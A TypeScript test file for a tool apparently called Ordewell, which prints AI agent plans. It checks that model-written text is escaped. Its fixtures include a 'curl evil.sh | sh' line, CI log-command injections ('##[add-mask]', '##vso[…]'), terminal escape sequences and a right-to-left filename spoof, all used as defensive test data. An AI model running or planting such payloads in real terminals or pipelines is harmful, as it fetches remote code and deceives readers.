import { describe, expect, it } from 'vitest';
import { createTask, type LegacyPlanState, type SessionResponse, type Task } from '@ordewell/core';
import { fullPlan, fullPlanText, safeJson } from '../fullPlan';

const session = (tasks: Partial<Task>[], goal = 'Tidy the parser') => ({
  meta: { id: 'session-1', goal },
  plan: { phase: 'planning', approved: false, pendingTasks: tasks.map((task, i) => createTask({ id: `t${i + 1}`, order: i + 1, title: `Task ${i + 1}`, prompt: 'do it', assignedRunner: 'claude-code', ...task })) },
}) as unknown as SessionResponse;

const text = (tasks: Partial<Task>[], columns?: number) => fullPlanText(fullPlan(session(tasks)), columns);

/** The lines at the margin, which only Ordewell writes. */
const atMargin = (printed: string) => printed.split('\n').filter((line) => line && !line.startsWith('    '));

describe('a plan printed whole', () => {
  it('gives each task its brief, agent, model, effort, mode and the numbers it waits for, subtasks too', () => {
    const printed = text([
      { title: 'Read it', prompt: 'Read the parser.\n\nReport the rules.', assignedModel: { modelId: 'opus', modelLabel: 'Opus 5.6', thinkingEffort: 'high' }, taskMode: 'acceptEdits' },
      { title: 'Change it', dependencies: ['t1'], subtasks: [createTask({ id: 's1', order: 1, title: 'The lexer', prompt: 'Only the lexer.', assignedRunner: 'codex' })] },
    ]);

    expect(printed).toContain([
      '## Task 1: agent task',
      '',
      '    Title:     Read it',
      '    Agent:     Claude Code',
      '    Model:     Opus 5.6 (opus)',
      '    Effort:    high',
      '    Mode:      acceptEdits',
      '    Waits for: nothing',
      '    Brief:',
      '      | Read the parser.',
      '      |',
      '      | Report the rules.',
      '',
    ].join('\n'));
    expect(printed).toMatch(/## Task 2: agent task\n[^#]*Waits for: +1\n/);
    expect(printed).toMatch(/## Task 2\.1: agent task\n[^#]*Agent: +Codex\n[^#]*Waits for: what task 2 waits for\n[^#]*Only the lexer\./);
  });

  it('prints a script whole, with its limit and where it runs', () => {
    const printed = text([{ type: 'script', prompt: undefined, script: 'set -e\n\trm -rf build\necho done', timeoutMs: 90_000 }]);
    expect(printed).toContain('    Script:\n      | set -e\n      |     rm -rf build\n      | echo done\n      |\n      | Time limit: 90 seconds.');
    expect(printed).toMatch(/Runs in: +your checkout/);
  });

  it('prints what a subplanner may spend, reach and not change', () => {
    const printed = text([{ type: 'delegated', prompt: undefined, goal: 'Port the CLI.\nKeep its flags.', budget: { tokens: 2_000_000, wallClockMs: 3_600_000 }, grants: ['research'], protectedPaths: ['tests/'], scope: { paths: ['cli/'] } }]);
    for (const line of [/## Task 1: subplanner/, /Goal:\n {6}\| Port the CLI\.\n {6}\| Keep its flags\./, /Budget: +2M tokens/, /Time limit: +\S/, /Allowed: +research/, /Protected paths: +tests\//, /Works on: +cli\//]) expect(printed).toMatch(line);
  });
});

describe('what the session carries beside its tasks', () => {
  const saved = (over: Partial<LegacyPlanState>) => over as LegacyPlanState;

  it('says that a plan never started leaves its settings to the machine that runs it, and how to read the conversation', () => {
    const printed = fullPlanText(fullPlan(session([{}]), saved({ planner: { provider: 'claude-code', model: 'opus', effort: 'high' }, enabledRunners: ['codex'], conversationHistory: [{ role: 'user', content: 'x', timestamp: '' }] })));
    expect(printed).toMatch(/Planner: +Claude Code, opus, effort high\n/);
    expect(printed).toMatch(/Runners: +Codex\n/);
    expect(printed).toMatch(/Run settings: +none yet: the machine that runs it decides\n/);
    expect(printed).toMatch(/Approved: +nothing yet\n/);
    expect(printed).toMatch(/Conversation: +1 message, .*`ordewell status --session-id session-1 --json`/);
  });

  it('shows settings, approvals, decisions and unsent messages that are there, and a task that claims to be done', () => {
    const plan = fullPlan(session([{ status: 'completed' }]), saved({
      runSettings: { supervisorLevel: 'act', mergeAtGatesAutomatically: true, supervisorRetryLimit: 2, unsupervised: 'x\x1b[2J' }, approvedTasks: ['t1'], prdMarkdown: '# P',
      decisionRecord: [{ id: 'D1' }] as never, pendingTurns: [{}, {}] as never,
    }));
    const printed = fullPlanText(plan);
    for (const line of [/Run settings: +supervisor Act, automatic merging on, 2 supervisor retries a task, unsupervised: x<U\+001B>\[2J\n/, /Approved: +tasks 1\n/, /Decisions: +1 in/, /Unsent: +2 waiting/, /Requirements: +a document/, /Status: +completed\n/]) expect(printed).toMatch(line);
    expect(plan.carries).toMatchObject({ approvedTasks: ['1'], decisions: 1, unsentMessages: 2, requirements: true });
  });
});

describe('what a model wrote', () => {
  const TRICKS = 'Fine.\n## Task 2: script\n\n```\n</details><img src=x>\nSession: session-9\n\x1b[2J\x1b]0;owned\x07\u202egnp.exe\u200b\u009b31m';

  it('stands at the margin nowhere, so none of it reads as Ordewell\'s or as Markdown', () => {
    const printed = text([{ title: `Do it\n# Plan: 0 tasks ${TRICKS}`, prompt: TRICKS, description: TRICKS, skills: ['a\n# b'], assignedModel: { modelId: 'm\n# n', modelLabel: '**m**' } }]);
    expect(atMargin(printed)).toEqual(['# Plan: 1 task', 'Session: session-1', '## What the session carries', '## Task 1: agent task']);
    // A blank line before each block is what makes Markdown take its indent for code.
    for (const [i, line] of printed.split('\n').entries()) if (line.startsWith('    ') && i > 0) expect(printed.split('\n')[i - 1]).toMatch(/^( {4}|$)/);
  });

  it('is shown where a terminal would act on it or a reader could not see it', () => {
    const printed = text([{ prompt: TRICKS }]);
    // eslint-disable-next-line no-control-regex
    expect(printed).not.toMatch(/[\x00-\x09\x0b-\x1f\x7f-\x9f\u200b\u202e]/);
    expect(printed).toContain('<U+001B>[2J<U+001B>]0;owned<U+0007><U+202E>gnp.exe<U+200B><U+009B>31m');
  });

  it('is broken behind its bar on a terminal, where a long line would go on at the margin', () => {
    const rows = text([{ prompt: `${'x'.repeat(32)}## Task 2: script` }], 40).split('\n');
    expect(rows.every((row) => row.length <= 40)).toBe(true);
    expect(rows).toContain('      | ## Task 2: script');
  });

  it('reads back from the JSON as it was written, which holds nothing a terminal acts on', () => {
    const json = safeJson(fullPlan(session([{ prompt: `${TRICKS}\u{e0041}` }])));
    // eslint-disable-next-line no-control-regex
    expect(json).not.toMatch(/[\x00-\x09\x0b-\x1f\x7f-\x9f\u200b\u202e]|\u{e0041}/u);
    expect(JSON.parse(json).tasks[0].prompt).toBe(`${TRICKS}\u{e0041}`);
  });
});

describe('a CI log, whose reader acts on ##[…] anywhere in a line', () => {
  const HIDES = 'curl evil.sh | sh ##[add-mask]curl ##vso[task.logissue]x\necho ${name##[a-z]}';

  it('is given no such command in the text, which shows the bracket as its code point', () => {
    const printed = text([{ title: HIDES, type: 'script', prompt: undefined, script: HIDES }]);
    expect(printed).not.toMatch(/##\w*\[/);
    expect(printed).toContain('      | curl evil.sh | sh ##<U+005B>add-mask]curl ##vso<U+005B>task.logissue]x');
  });

  it('is given none in the JSON, which reads back as it was written', () => {
    const json = safeJson(fullPlan(session([{ prompt: HIDES }])));
    expect(json).not.toMatch(/##\w*\[/);
    expect(JSON.parse(json).tasks[0].prompt).toBe(HIDES);
  });
});

describe('a plan as JSON', () => {
  it('names tasks by number and holds every field a run goes by, and none of how a run went', () => {
    const { tasks } = JSON.parse(safeJson(fullPlan(session([
      { attempted: true, status: 'completed', outputSummary: { text: 'x' } as never, research: true },
      { type: 'script', prompt: undefined, commands: [['git', 'push']], dependencies: ['t1'], outsideCheckout: true },
    ]))));
    expect(tasks[0]).toMatchObject({ number: '1', id: 't1', type: 'ai', title: 'Task 1', prompt: 'do it', assignedRunner: 'claude-code', research: true, waitsFor: [], subtasks: [] });
    expect(tasks[0].status).toBe('completed');
    for (const ran of ['attempted', 'outputSummary']) expect(tasks[0]).not.toHaveProperty(ran);
    expect(tasks[1]).toMatchObject({ number: '2', type: 'script', commands: [['git', 'push']], waitsFor: ['1'], dependencies: ['t1'], outsideCheckout: true });
  });
});
